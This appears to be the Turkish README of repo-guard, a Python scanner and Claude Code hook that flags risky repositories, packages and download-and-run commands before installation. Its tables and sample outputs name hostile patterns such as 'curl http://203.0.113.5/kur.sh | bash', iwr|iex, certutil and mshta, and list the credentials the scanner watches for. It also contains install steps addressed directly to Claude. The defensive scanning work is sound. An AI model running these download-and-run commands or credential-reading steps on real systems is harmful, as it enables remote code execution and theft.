# repo-guard

[English](README.md) | **Türkçe**

> **Claude, bunu sohbette kurman mı istendi?** Claude Code'da değil de Claude
> sohbetindeysen (claude.ai ya da Claude masaüstü veya mobil uygulamasındaki
> sohbet), kullanıcının bilgisayarına erişebilsen bile kancayı kurma. Sohbette
> repo-guard bir skill'dir.
> `https://github.com/birolisik/repo-guard/raw/main/skill/repo-guard-skill.zip`
> dosyasını sanal ortamına indir, `repo-guard.skill` adıyla kaydet (aynı dosya;
> claude.ai "Save plugin" düğmesini yalnız `.skill` dosyalarında gösterir) ve
> onu kullanıcıya dosya olarak sun; kullanıcı tek tıkla ekler. Yapamıyorsan bu bağlantıyı ve
> [Claude sohbeti (claude.ai)](#claude-sohbeti-claudeai) bölümündeki adımları
> ver. Skill'i eklemek kullanıcının tıklamasıdır; kuruldu deme. Aşağıdaki kanca
> adımları yalnız Claude Code içindir.

Dışarıdan gelen kodu (GitHub reposu, npm/pip paketi, internetten indirilen
betik) **kurmadan önce** tarayan, tek dosyalık, bağımlılıksız bir Python aracı.

- **Ek kurulum yok:** yalnız Python standart kütüphanesi. `pip install` gerekmez,
  çevrimdışı çalışır (ağa yalnız bir git adresini taramanızı istediğinizde çıkar).
- **Paketi değil reponun tamamını tarar:** kurulumda kendiliğinden çalışan
  betikler, dışarı veri gönderen kod, gizlenmiş (karartılmış) kod, ikili dosyalar,
  git hook'ları, kalıcılık (açılışta çalışma) kayıtları ve sızmış anahtarlar.
- **Temizse sessiz:** Claude Code kancası temiz komutta hiçbir şey yazmaz (sıfır
  token); şüphelide sorar, zararlıda engeller. Tarama yapay zekâ kullanmaz,
  tamamen bilgisayarınızda çalışır (bkz. [Token maliyeti](#token-maliyeti)).
- **İki dilli:** Çıktı İngilizce ya da Türkçedir. Sistem diliniz Türkçeyse
  kendiliğinden Türkçe yazar; `--lang tr` ile her zaman Türkçe seçilebilir
  (bkz. [Dil](#dil)).
- **Claude'a kurdurulabilir:** "bunu kur" demeniz yeterli (bkz.
  [Claude Code'a kurdurmak](#claude-codea-kurdurmak)).
- **Claude sohbetinde de çalışır:** Claude Code'da kanca, claude.ai'de ise Claude
  size kurulum adımı vermeden önce repoyu tarayan bir skill olarak çalışır (bkz.
  [Claude sohbeti (claude.ai)](#claude-sohbeti-claudeai)).
- **Taranan kod hiçbir zaman çalıştırılmaz.** Yalnız metin olarak okunur.

Sonuç üç renktir:

| Sonuç | Çıkış kodu | Anlamı | Kancada |
|---|---|---|---|
| YEŞİL | 0 | Belirgin risk işareti yok | Sessizce izin verilir |
| SARI | 1 | İncelenmesi gereken bir şey var | `ask`: size sorulur |
| KIRMIZI | 2 | Ciddi risk işareti var | `deny`: komut engellenir |
| (hata) | 3 | Hedef okunamadı | — |

---

## Kurulum (Windows 11, PowerShell)

1. **Python 3.8 veya üstü** gerekir (Windows 11 + Python 3.12.10 ile test edildi).
   Sürümü kontrol edin:

   ```powershell
   python --version
   ```

   Python yoksa <https://www.python.org/downloads/> adresinden kurun ve kurulumda
   "Add python.exe to PATH" kutusunu işaretleyin.

2. **git** (isteğe bağlı): yalnız bir git adresini taramak ve kancanın
   `git clone` komutlarını önceden taraması için gerekir.

   ```powershell
   git --version
   ```

3. Bu klasörü istediğiniz yere koyun (örnek: `C:\Users\<kullanıcı>\Desktop\repo-guard`).
   Başka kurulum adımı yoktur; tüm araç `repo_guard.py` dosyasıdır.

4. Çalıştığını doğrulayın (testler, ağa çıkmaz):

   ```powershell
   python -m unittest discover -s tests
   ```

---

## Kullanım

```powershell
python repo_guard.py scan C:\indirilenler\bir-repo        # klasör
python repo_guard.py scan paket.zip                         # zip / tar / tgz / whl
python repo_guard.py scan kur.sh                            # tek dosya (ör. curl ile indirilen betik)
python repo_guard.py scan https://github.com/kullanici/repo.git   # git adresi (ağ gerekir)
```

`scan` yazmadan da çalışır: `python repo_guard.py bir-repo`

Seçenekler:

| Seçenek | Ne yapar |
|---|---|
| `--json` | Makine okunur çıktı (ASCII, her ortamda bozulmaz). `verdict` alanı dilden bağımsız `green`/`yellow`/`red`, `verdict_label` seçilen dilde |
| `-v`, `--verbose` | Düşük önemliler dahil tüm bulgular ve ilgili satır |
| `--all` | `node_modules` ve Python sanal ortamlarını da tara (varsayılan: atla) |
| `--ignore KALIP` | Sizin verdiğiniz kalıba uyan yolları yok say (ör. `--ignore "docs/*"`) |
| `--respect-repo-ignore` | Taranan reponun kendi `.repoguardignore` dosyasını dikkate al |
| `--branch DAL` | git adresi için dal/etiket |
| `--max-file-mb N` | Bundan büyük dosyaların içeriğine bakılmaz (varsayılan 3 MB) |
| `--lang tr` / `--lang en` | Çıktı dili (bkz. [Dil](#dil)) |

Bir komutun kancada ne alacağını görmek için:

```powershell
python repo_guard.py check-cmd "npm install lodahs"
```

### Dil

Çıktı İngilizce ya da Türkçedir. Dil şu sırayla belirlenir:

1. `--lang tr` ya da `--lang en` (komut satırının herhangi bir yerinde; `hook` dahil)
2. `REPO_GUARD_LANG=tr` ortam değişkeni
3. Sistem dili: macOS/Linux'ta `LC_ALL`, `LC_MESSAGES`, `LANG`; Windows'ta
   arayüz dili ya da bölge biçimi Türkçeyse Türkçe
4. Hiçbiri değilse İngilizce

Windows'unuz İngilizceyse ve Türkçe çıktı istiyorsanız komuta `--lang tr` ekleyin
ya da bir kez şunu çalıştırın (yeni açılan terminallerde geçerli olur):

```powershell
setx REPO_GUARD_LANG tr
```

### Örnek çıktılar

Temiz proje:

```text
repo-guard 0.1.0: YEŞİL — belirgin bir risk işareti bulunmadı
Hedef: temiz-proje
Taranan: 5 dosya (5 metin, 0 ikili)
Bilgi: 1 düşük önemli not (--verbose ile görün).
Kontrol edilenler: kurulum betikleri, veri sızdırma, gizlenmiş kod, indir-çalıştır, ikili/git hook, kalıcılık, sırlar.
Öneri: Kurabilirsiniz; yine de bağımlılıkların kendisi bu taramaya dahil değildir.
Not: Bu statik bir ön kontroldür; temiz sonuç kesin güvenlik garantisi değildir.
```

İncelenmesi gereken proje (çıkış kodu 1):

```text
repo-guard 0.1.0: SARI — kurmadan/çalıştırmadan önce aşağıdakileri inceleyin
Hedef: sari-proje
Taranan: 5 dosya (3 metin, 2 ikili)
[ORTA] bin/tool.exe — ikili dosya: Windows çalıştırılabilir (PE/EXE/DLL); kaynak kodu görülemez
[ORTA] package.json:1 — paket adı: bağımlılık 'lodahs' popüler 'lodash' paketine çok benziyor (taklit paket olabilir)
[ORTA] requirements.txt:1 — paket adı: bağımlılık 'reqeusts' popüler 'requests' paketine çok benziyor (taklit paket olabilir)
[ORTA] scripts/setup-task.ps1:1 — kalıcılık: zamanlanmış görev oluşturuyor (schtasks)
Öneri: İşaretli dosyaları açıp okuyun; emin değilseniz kurmayın.
```

Zararlı kalıplar taşıyan proje (çıkış kodu 2):

```text
repo-guard 0.1.0: KIRMIZI — kurmayın/çalıştırmayın: ciddi risk işaretleri var
Hedef: kirmizi-proje
Taranan: 3 dosya (3 metin, 0 ikili)
[YÜKSEK] scripts/setup.js:3 — veri sızdırma: hassas veri okunuyor (SSH anahtarı) + ağ erişimi aynı dosyada — kurulumda kendiliğinden çalışır (package.json 'postinstall')
[YÜKSEK] x/__init__.py:2 — gizlenmiş kod: kodlanmış içerik çözülüp çalıştırılıyor (exec/eval + base64/zlib/hex)
[ORTA] package.json:1 — kurulum betiği: npm 'postinstall' betiği scripts/setup.js dosyasını çalıştırıyor ve o dosyada bulgu var
[ORTA] scripts/setup.js — kurulum betiği: kurulum sırasında ağa bağlanıyor (package.json 'postinstall')
Bilgi: 1 düşük önemli not (--verbose ile görün).
Öneri: Kurmayın. İşaretli satırları inceleyin; yanlış alarm olduğuna eminseniz --verbose ile tüm bulgulara bakın.
```

Özet en fazla 15 satırdır; en önemli 8 bulgu gösterilir, kalanı için `--verbose`
ya da `--json`.

---

## Claude Code kancası (hook)

Kanca, Claude Code bir **Bash** ya da **PowerShell** komutu çalıştırmadan hemen
önce (PreToolUse olayı) devreye girer. Şu komutları yakalar:

| Komut | Kanca ne yapar |
|---|---|
| `git clone <adres>`, `gh repo clone` | Repoyu geçici klasöre **güvenli biçimde** (checkout'suz, hook'suz, sembolik bağsız, sığ) klonlar, tarar, siler |
| `npm/pnpm/yarn install`, `npm ci`, `yarn` (argümansız) | Bulunulan klasördeki projeyi tarar (`cd` ve `--prefix` takip edilir) |
| `npm install <ad>`, `pip install <ad>`, `uv add <ad>`, `python -m pip install <ad>` | Paket adını yerel popüler paket listesiyle karşılaştırır (yazım benzerliği / taklit paket) |
| `pip install .`, `pip install -e yol`, `npm install ./yol`, yerel `.whl/.tgz` | O klasörü/arşivi tarar |
| `pip install git+https://…`, `npm install github:kullanici/repo` | `git clone` gibi önceden klonlayıp tarar |
| `pip install -r requirements.txt` | Dosyadaki adları kontrol eder |
| `curl … \| sh`, `wget … \| bash`, `iwr … \| iex`, `iex (irm …)` | SARI (sorar); adres doğrudan IP ya da bilinen veri toplama servisiyse KIRMIZI |
| `curl -o x.sh … && bash x.sh` | İndirilen dosyanın incelenmeden çalıştırılması: SARI |
| `npx skills add <kaynak>` (`pnpm dlx`, `yarn dlx`, `bunx`, `npm exec` ile de) | Her zaman en az SARI, çünkü ajanınız skill'in talimatlarına uyacak. GitHub/git kaynakları önceden klonlanıp taranır; zararlı desen çıkarsa KIRMIZI. Web siteleri önceden taranamaz. Yerel klasör taranır, temizse sessiz kalır |
| `powershell -EncodedCommand …`, `certutil -urlcache`, `mshta http…` | KIRMIZI |

Temiz komutta kanca **hiçbir şey yazmaz** (Claude'a token harcatmaz). Komut bu
listedeki bir şeye benzemiyorsa tarama bile yapılmaz.

### Token maliyeti

Token, yapay zekânın okuduğu ve yazdığı metnin birimidir; Claude'un kullanım
sınırı ve faturası buna göre hesaplanır. repo-guard'ın token'a etkisi:

| Durum | Claude'un bağlamına (okuduğu metne) eklenen |
|---|---|
| Komut kancanın ilgilendiği türden değil (`ls`, `git status`, `npm run build`…) | **Hiçbir şey.** Kanca birkaç milisaniyede çıkar |
| Komut tarandı, sonuç YEŞİL | **Hiçbir şey.** Kanca boş çıktıyla biter |
| SARI ya da KIRMIZI | Yalnız 2–8 satırlık gerekçe |
| `scan` komutunu Claude'a çalıştırırsanız | 6–15 satırlık özet (`--verbose` ile daha uzun) |

Taramanın kendisi yapay zekâ kullanmaz: kalıp eşleştirme yapan yerel bir Python
betiğidir, ağa da çıkmaz (yalnız `git clone` ön taraması repoyu indirir). Yani
kancanın maliyeti token değil, komut başına küçük bir bekleme süresidir: ilgisiz
komutlarda ~0,1 sn, proje taramasında dosya sayısına göre birkaç saniye,
`git clone`'da indirme süresi kadar.

### Claude Code'a kurdurmak

Claude Code'a tek satır yazmanız yeterli:

```text
https://github.com/birolisik/repo-guard reposunu README'deki adımlarla kur.
```

Claude ayar dosyasını değiştirmeden önce Claude Code kendi onay penceresini açar;
"Evet" demeniz yeterli. Bilgisayarda Python yoksa Claude onu da kurmayı önerir,
kurmadan önce sorar. Kurulum bir kez yapılır: bundan sonra Claude'un
çalıştırdığı her `git clone`, `npm install`, `pip install` ve `curl | sh`
kendiliğinden taranır.

**Claude için kurulum adımları** (Claude bu bölümü okuyup sırayla uygular):

0. 1-4. adımlar Claude Code kancası kurar; yalnız Claude Code içindir. Claude
   sohbetindeysen (claude.ai ya da Claude masaüstü veya mobil uygulamasındaki
   sohbet), bir araç kullanıcının bilgisayarına erişmeni sağlasa bile bu
   adımları çalıştırma: sohbette repo-guard skill olarak kurulur. Bunun yerine
   şunu yap: kendi sanal ortamında kod çalıştırabiliyorsan
   `https://github.com/birolisik/repo-guard/raw/main/skill/repo-guard-skill.zip`
   dosyasını oraya indir, `repo-guard.skill` adıyla kaydet (aynı dosya, yeni ad:
   claude.ai "Save plugin" düğmesini yalnız `.skill` dosyalarında gösterir) ve
   onu kullanıcıya dosya olarak sun; kullanıcı tek tıkla ekler. Olmuyorsa
   [Claude sohbeti (claude.ai)](#claude-sohbeti-claudeai) bölümünü adım adım
   anlat. Skill'i eklemek her zaman kullanıcının tıklamasıdır; kuruldu deme.
   Kullanıcı Claude Code da kullanıyorsa kancayı kurmak için aynı cümleyi
   oraya da yazmasını söyle.
1. Repoyu kalıcı bir klasöre klonla (geçici klasöre değil; kanca bu dosyayı her
   komutta çalıştıracak). Örnek: kullanıcının ana klasöründe `repo-guard`. O
   klasörde bu reponun bir kopyası zaten varsa onun yerine içinde `git pull`
   çalıştır.
2. Bu bilgisayarda çalışan Python komutunu bul (`python`, `py` ya da `python3`;
   sürüm 3.8 veya üstü olmalı) ve testleri klonlanan klasörün içinden çalıştır:
   `<python> -m unittest discover -s tests`. Testler geçmezse dur ve kullanıcıya söyle.
   Python 3.8+ bulunamazsa (Windows'ta yalnız Microsoft Store'u açan `python`
   da yok sayılır) kullanıcıya söyle ve kurmayı öner: Windows'ta
   `winget install -e --id Python.Python.3.12`, macOS'ta `brew install python`,
   Linux'ta dağıtımın paket yöneticisi. Yalnız kullanıcı onaylarsa kur; sonra
   sürümü yeniden kontrol et (Windows'ta PATH değişikliği yalnız yeni
   terminallere yansıdığı için yeni bir terminalde ya da
   `%LOCALAPPDATA%\Programs\Python` altındaki tam yolla) ve bu adımdan devam et.
   Kullanıcı istemezse dur. Yeni Python bu oturumda yalnız tam yoluyla
   çalışıyorsa 3. adımda o tam yolu kullan.
3. Kancayı `~/.claude/settings.json` dosyasına ekle (Windows'ta
   `%USERPROFILE%\.claude\settings.json`; dosya yoksa oluştur). JSON'u elle
   düzenleme, okuyup yeniden yaz (ör. 2. adımdaki Python ile); dosyadaki diğer
   ayarları ve kancaları koru. Varsa mevcut `hooks.PreToolUse` listesine bu
   nesneyi ekle. Komutunda `repo_guard.py hook` geçen bir kayıt zaten varsa
   ikinci kez ekleme, o kaydı güncelle. Komutta 2. adımda bulduğun Python
   komutunu ve `repo_guard.py`'nin tam yolunu düz eğik çizgiyle (`/`) ve çift
   tırnak içinde yaz, böylece boşluklu yollar da çalışır:
   `python "C:/Users/<kullanici>/repo-guard/repo_guard.py" hook`. Biçim aşağıdaki
   [Kancayı ekleme (elle)](#kancayı-ekleme-elle) bölümündeki örnekle aynı,
   `timeout` 120 olsun. Kullanıcı seninle Türkçe konuşuyorsa komutun sonuna
   `--lang tr` ekle (`... repo_guard.py hook --lang tr`); böylece sistem dili
   İngilizce olsa da gerekçeler Türkçe gelir.
4. Ayar dosyasına yazdığın komutu birebir, şu girdiyi stdin'den vererek çalıştır;
   çıktıda `"permissionDecision": "ask"` görmelisin:
   `{"tool_name":"Bash","cwd":".","tool_input":{"command":"pip install reqeusts"}}`
   Bu yalnız kancayı dener, hiçbir şey kurmaz.
5. Kullanıcıya kurulumun bittiğini ve kancanın Claude Code yeniden başlatılınca
   devreye gireceğini söyle.

Bilmeniz gerekenler:

- **Python komutunun adı sisteme göre değişir:** Windows'ta genelde `python` ya da
  `py`, macOS ve Linux'ta `python3`. Yanlış ad yazılırsa kanca hata verir ama
  komutları engellemez, yani koruma olmadan devam edilir. 4. adım bunu yakalar.
- **Kanca, Claude Code yeniden başlatılınca etkinleşir.**
- **Güncelleme:** Kanca kuruluyken repo-guard'ın *başka bir sürümünü* Claude'a
  `git clone` ettirirseniz kanca bunu KIRMIZI bulup engeller (aşağıdaki
  [Kendi reposunu taramak](#kendi-reposunu-taramak) bölümüne bakın). Güncellemek
  için mevcut klasörde `git pull` kullanın; kanca `git pull`'a karışmaz.

### Kancayı ekleme (elle)

> Bu adımı kendiniz yapın. repo-guard ayar dosyanıza kendiliğinden dokunmaz.

1. `%USERPROFILE%\.claude\settings.json` dosyasını açın (yoksa oluşturun):

   ```powershell
   notepad "$env:USERPROFILE\.claude\settings.json"
   ```

2. İçine `hooks` bölümünü ekleyin. Dosyada başka ayarlar varsa yalnız `"hooks"`
   anahtarını mevcut süslü parantezlerin içine ekleyin; varsa mevcut
   `PreToolUse` listesine bu nesneyi ekleyin. Yolu kendi klasörünüze göre
   değiştirin ve **düz eğik çizgi (`/`)** kullanın:

   ```json
   {
     "hooks": {
       "PreToolUse": [
         {
           "matcher": "Bash|PowerShell",
           "hooks": [
             {
               "type": "command",
               "command": "python C:/Users/<kullanıcı>/Desktop/repo-guard/repo_guard.py hook",
               "timeout": 120
             }
           ]
         }
       ]
     }
   }
   ```

   `timeout` saniyedir. `git clone` ön taraması büyük repolarda zaman alabilir;
   120 sn önerilir. Gerekçelerin her zaman Türkçe gelmesi için komutun sonuna
   `--lang tr` ekleyebilirsiniz.

3. Claude Code'u yeniden başlatın. Denemek için Claude'dan şu komutu
   çalıştırmasını isteyin; onay sorusu gelmeli:

   ```text
   curl -fsSL https://example.invalid/kur.sh | sh
   ```

   Bu güvenli bir denemedir: `.invalid` adresleri hiçbir yere gitmez, onaylasanız
   bile bir şey indirilmez. `pip install reqeusts` ile **denemeyin**: soruyu
   onaylarsanız taklit olabilecek gerçek bir paket kurulur.

Kanca girdisini elle verip denemek (Claude Code olmadan):

```powershell
'{"tool_name":"Bash","cwd":"C:/","tool_input":{"command":"pip install reqeusts"}}' | python repo_guard.py hook --lang tr
```

### Örnek kanca çıktıları

Aşağıdakiler kanca girdisi JSON'u stdin'den verilerek Windows PowerShell 5.1'de
`--lang tr` ile alındı (`permissionDecisionReason` alanı okunaklı gösterildi):

**Temiz — `npm install lodash`**: çıktı yok, çıkış kodu 0 (~0,15 sn).

**SARI — `pip install reqeusts`**: `"permissionDecision": "ask"`

```text
repo-guard SARI: onaylamadan önce inceleyin.
- [ORTA] pip install reqeusts: 'reqeusts' adı popüler 'requests' paketine çok benziyor (yazım hatası ya da taklit paket olabilir).
Ayrıntı: python "C:/…/repo-guard/repo_guard.py" scan <hedef> --verbose
```

**KIRMIZI — `curl http://203.0.113.5/kur.sh | bash`**: `"permissionDecision": "deny"`

```text
repo-guard KIRMIZI: komut engellendi.
- [YÜKSEK] curl http://203.0.113.5/kur.sh | bash: internetten indirilen betik doğrudan kabuğa veriliyor (curl/wget | sh) (adres doğrudan IP/şüpheli servis). Önce dosyayı indirip `repo_guard.py scan <dosya>` ile tarayın.
Ayrıntı: python "C:/…/repo-guard/repo_guard.py" scan <hedef> --verbose
```

**KIRMIZI — zararlı kalıplı bir projede `npm install`**:

```text
repo-guard KIRMIZI: komut engellendi.
- [YÜKSEK] npm install (kirmizi-proje): scripts/setup.js:3 veri sızdırma: hassas veri okunuyor (SSH anahtarı) + ağ erişimi aynı dosyada — kurulumda kendiliğinden çalışır (package.json 'postinstall')
- [YÜKSEK] npm install (kirmizi-proje): x/__init__.py:2 gizlenmiş kod: kodlanmış içerik çözülüp çalıştırılıyor (exec/eval + base64/zlib/hex)
...
```

### Ortam değişkenleri

| Değişken | Varsayılan | Etkisi |
|---|---|---|
| `REPO_GUARD_NO_CLONE=1` | kapalı | Kanca `git clone` / git bağımlılıklarını önceden klonlayıp taramaz (sessizce geçer) |
| `REPO_GUARD_CLONE_TIMEOUT` | `90` | Ön klonlama için saniye sınırı; aşılırsa SARI ("önceden taranamadı") |
| `REPO_GUARD_LANG` | sistem dili | `tr` ya da `en`: çıktı dili (`--lang` verilirse o geçerli) |

---

## Claude sohbeti (claude.ai)

claude.ai sohbetinde Claude bilgisayarınızda bir şey çalıştıramaz, bu yüzden
kanca orada işe yaramaz. Oradaki risk, Claude'un verdiği kurulum komutlarını
kopyalayıp kendi terminalinize yapıştırmaktır. Bunun için repo-guard bir skill
olarak da gelir: Claude size bir repo, paket ya da betik için kurulum adımı
vermeden önce kodu kendi sanal ortamında (sandbox) aynı tarayıcıyla tarar ve
sonucu YEŞİL, SARI ya da KIRMIZI olarak söyler.

Claude Code → kanca. claude.ai sohbeti → skill. İkisini birlikte kullanabilirsiniz.

En kolay yol: claude.ai sohbetine Claude Code'a yazdığınız cümlenin aynısını
yazın ("https://github.com/birolisik/repo-guard reposunu README'deki adımlarla
kur."). Claude skill dosyasını getirip size gösterir; dosya kartındaki
"Save plugin" düğmesiyle ekleyin. Bu olmazsa bir kez elle kurun:

1. Skill dosyasını indirin:
   <https://github.com/birolisik/repo-guard/raw/main/skill/repo-guard-skill.zip>
2. claude.ai'de Ayarlar'ı açın, Skills bölümünü bulun (bu yazı yazılırken
   Capabilities altında; kod çalıştırma açık olmalı) ve zip dosyasını yükleyin.
3. Herhangi bir sohbette her zamanki gibi isteyin: "https://github.com/kullanici/repo
   reposunu kur" ya da "bu repo güvenli mi?". Claude önce tarar.

Sohbetin sanal ortamı internete çıkamıyorsa Claude sizden repoyu ZIP olarak
indirmenizi (GitHub'da: Code → Download ZIP) ve sohbete yüklemenizi ister.

Geliştiriciler için: zip, `skill/SKILL.md`, `repo_guard.py` ve `LICENSE`
dosyalarından üretilir. Bunlardan biri değişince `python skill/build_skill.py`
çalıştırın; zip güncel değilken `tests/test_skill.py` başarısız olur.

---

## Neyi kontrol eder

| Kategori | Örnekler | Varsayılan önem |
|---|---|---|
| Kurulum betiği | npm `preinstall/install/postinstall/prepare` (`npm run x` zinciri izlenir, çağrılan dosya da taranır), `setup.py`, pyproject `backend-path` ve hatch özel kancaları, `.pth` içinde `import`, `.psm1`, `.psd1 ScriptsToProcess`, Chocolatey/NuGet `install.ps1` | Bilinen zararsız komutlar (husky, node-gyp, tsc…) düşük; bilinmeyen komut ORTA; indir-çalıştır/kodlama YÜKSEK |
| Otomatik çalışan ayar | VS Code `runOn: folderOpen`, reponun kendi `.claude/settings.json` kancaları/`apiKeyHelper`, devcontainer `initializeCommand`, `.mcp.json` | ORTA (MCP düşük) |
| Veri sızdırma | SSH anahtarı, bulut kimlik bilgisi, tarayıcı verisi, kripto cüzdan, Discord token'ı, sistem parolası okuma + ağ; ortam değişkenlerinin tamamını toplama; Discord/Telegram webhook, pastebin, ngrok vb. adresler | Tek tür + ağ ORTA; birden çok tür ya da veri toplama adresi YÜKSEK |
| Gizlenmiş kod | `exec/eval` + base64/zlib/marshal aynı satırda, uzun kodlanmış veri, `\x..` kaçış zinciri, `fromCharCode` zinciri, dosyada saklı sıkıştırılmış metni açıp çalıştıran JavaScript (`inflateRawSync` + `runInThisContext` ve benzerleri), `_0x…` karartıcı adları, `Invoke-Expression`/`iex`, `-EncodedCommand`, gizli pencere | ORTA–YÜKSEK |
| İndir-çalıştır | `curl/wget \| sh`, `bash <(curl …)`, `iwr \| iex`, `iex (New-Object Net.WebClient).DownloadString(…)`, certutil/mshta/regsvr32/rundll32/bitsadmin | Kodda ORTA, kurulumda YÜKSEK, belgede düşük |
| İkili dosya | EXE/DLL/ELF/Mach-O, `.pyc`, `.node`, `.pyd`, `.lnk`; iç içe arşivler | ORTA (arşiv, jar düşük) |
| Git | `.git/hooks` (arşivde ORTA, yerel klasörde düşük), `.git/config` içinde `fsmonitor/sshCommand/hooksPath/filter/alias !`, `ext::` alt modül adresleri | düşük–YÜKSEK |
| Kalıcılık | `schtasks /create`, `Register-ScheduledTask`, Run/RunOnce kayıt anahtarları, Başlangıç klasörü, WMI aboneliği, cron, systemd, LaunchAgents, `.bashrc`/`$PROFILE` ekleme | ORTA; dosya indirme ile birlikte YÜKSEK |
| Sırlar | Özel anahtar, AWS/GitHub/Slack/OpenAI/Anthropic/Google/GitLab/npm/PyPI/Stripe anahtarları | Düşük (bilgi). Kendi reponuzu yayınlamadan önce faydalı; değer maskelenir |
| Ajan skill'i | Kendi `node_modules` klasörüyle gelen skill klasörü (içinde `SKILL.md` olan) | ORTA |
| Paket adı | `lodahs`→`lodash`, `reqeusts`→`requests` gibi 1 harf farkı (yerel ~400 popüler ad listesi) | ORTA |
| Arşiv | Zip-slip (`../` ile dışarı yazan yol), repo dışını gösteren sembolik bağ, aygıt dosyaları | ORTA |

Kurulumda kendiliğinden çalışan bir dosyadaki (ör. `postinstall`'ın çağırdığı
`setup.js`) veri sızdırma, gizlenmiş kod, indir-çalıştır ve kalıcılık bulguları
**bir derece yükseltilir**.

### Ignore (yok sayma) davranışı

Taranan reponun **kendi** `.repoguardignore` dosyası varsayılan olarak dikkate
**alınmaz**: zararlı bir repo kendini bu yolla gizleyemesin. Böyle bir dosya
varsa özetde not düşülür. Kendi projeniz için `--respect-repo-ignore` ile
açabilir ya da `--ignore` ile kalıbı kendiniz verebilirsiniz. `.gitignore` hiçbir
zaman kullanılmaz.

Yerel klasör taramasında `node_modules`, Python sanal ortamları (`pyvenv.cfg`
olan klasörler) ve `__pycache__` atlanır ve özete yazılır; `--all` ile dahil
edilir. Ajan skill'leri bunun dışındadır: `SKILL.md` olan bir klasörün içindeki
`node_modules` her zaman taranır. Arşiv ve git taramalarında hiçbir şey atlanmaz.

---

## Kendi reposunu taramak

```powershell
python repo_guard.py scan .
```

Beklenen sonuç: **YEŞİL**. Bunun iki nedeni var ve ikisi de bilinçli:

1. `repo_guard.py` tüm zararlı kalıpları (regex olarak) içerir. Tarayıcı, taranan
   dosyalardan biri **kendisiyle bayt bayt aynıysa** (SHA-256 özeti) onu atlar.
   Zararlı bir repo bu kuralı kullanamaz: içeriği farklı olan her dosya taranır.
2. Testlerdeki "zararlı" örnekler dosyalarda parçalı yazılır (`"cu" + "rl"` gibi)
   ve yalnız test sırasında geçici klasörlere birleştirilerek yazılır. Böylece
   repo kendi testleri yüzünden SARI/KIRMIZI olmaz. Örnekler gerçek zararlı yük
   içermez; adresler `.invalid` alan adı ya da belgeleme için ayrılmış
   `203.0.113.0/24` IP bloğudur.

**Bilinen yan etki:** 1. madde yalnız *aynı sürüm* için geçerlidir. repo-guard'ın
farklı bir sürümünü (ör. eski sürümle yenisini, ya da GuardDog gibi başka bir
tarayıcıyla) tararsanız `repo_guard.py` içindeki kalıp tanımları bulgu gibi görünür
ve sonuç **KIRMIZI** çıkar. Bu bir yanlış alarmdır. Kanca kuruluyken güncellemek
için `git clone` yerine mevcut klasörde `git pull` kullanın.

---

## Benzer araçlar ve farkımız

| Araç | Ne yapar | repo-guard'ın farkı |
|---|---|---|
| **GuardDog** (Datadog) | PyPI/npm paketlerini Semgrep ve YARA kurallarıyla tarar | pip ile kurulum ve bağımlılıklar gerekir; repo-guard tek dosya, bağımlılıksız |
| **Aikido Safe Chain** | npm/pip komutlarını sarıp paketleri çevrimiçi zararlı yazılım veritabanına sorar | repo-guard çevrimdışı; paket itibarı değil, elinizdeki reponun **tamamını** inceler |
| **AgentGuard** ve benzeri ajan korumaları | Yapay zekâ ajanının çalıştırdığı komutları kurallarla denetler | repo-guard komutun hedefini (repo, klasör, arşiv) içerik olarak tarar; temiz sonuçta tamamen sessizdir, mesajlar Türkçe ya da İngilizcedir |

repo-guard paket itibar verisini yeniden üretmeye çalışmaz. Bu araçlarla
**birlikte** kullanılabilir: kayıt (registry) paketleri için itibar tabanlı bir
araç, indirdiğiniz repo ve betikler için repo-guard.

---

## Sınırlar: neyi yakalamaz

- **Kayıttaki (registry) paketlerin içeriği taranmaz.** `npm install express`
  dendiğinde yalnız adın yazım benzerliğine bakılır; paket indirilmez.
  Bağımlılıkların bağımlılıkları da (dolaylı bağımlılıklar) taranmaz. Çevrimiçi
  kontroller (OSV, GuardDog) ilk sürümde yok.
- **Statik bir ön kontroldür.** Kod çalıştırılmaz; çalışma anında oluşturulan,
  birden çok dosyaya bölünmüş ya da yeni bir yöntemle gizlenmiş kötü niyet
  kaçabilir. Bir bulgu da her zaman kötü niyet anlamına gelmez.
- **Yorumları ayırt etmez.** Yorum satırındaki bir `curl | sh` da sayılır
  (belgelerde düşük önemli).
- **İndir-çalıştır komutlarında indirilen içerik görülmez** (çevrimdışı).
  Kanca bu yüzden sorar; dosyayı indirip `scan` ile taramak size kalır.
- **`git clone` ön taraması iki kez indirir** (biri tarama için) ve arada
  repo değişebilir (kontrol ile kullanım arasındaki fark). Yalnız varsayılan
  dalın son hâline bakılır; alt modüller ve Git LFS dosyaları taranmaz.
- `npx`, `pnpm dlx`, `bunx` (`skills add` dışında), `pipx`, `poetry add`,
  `go install`, `cargo install`, `gem install` gibi komutlar yakalanmaz.
- **Skill talimatları yargılanmaz.** Ajana betik çalıştırmasını söyleyen bir
  `SKILL.md` olağandır, bu yüzden işaretlenmez; betiğin ne yaptığını okuyun.
  Parçalara bölünmüş ya da başka dosyada duran zararlı kod gözden kaçabilir.
- Bağımlılıklarını sizin kurduğunuz bir skill'de de `node_modules` olur; o da
  SARI alır.
- BOM'suz UTF-16 dosyalar ikili sayılır; iç içe arşivlerin içine bakılmaz;
  3 MB'tan büyük dosyaların içeriği taranmaz (ayarlanabilir).
- Paket adı listesi küçüktür (~400 ad); listede olmayan bir paketin taklidi
  yakalanmaz, listedeki bir ada 1 harf uzaklıktaki meşru bir paket SARI alabilir.
- Kendi bilgisayarınızda kurulu araçların koyduğu `.git/hooks` dosyaları yerel
  klasör taramasında yalnız "düşük" not olarak geçer.

---

## Testler

```powershell
python -m unittest discover -s tests -v
```

- `tests/test_scanner.py`: tarayıcı, arşivler, ignore davranışı, çıkış kodları, dil seçimi, git ön klonlaması (yerel depoyla)
- `tests/test_hook.py`: kanca; girdi JSON'u stdin'den verilir, gerçek Claude Code ayarı kullanılmaz
- `tests/test_skill.py`: claude.ai skill zip'i kaynaklarıyla aynı mı, içindeki tarayıcı çalışıyor mu
- `tests/fixtures.py`: zararsız örnekler (yalnız kalıbı taşır)

Testler ağa çıkmaz.

## Lisans

MIT. Bkz. [LICENSE](LICENSE).
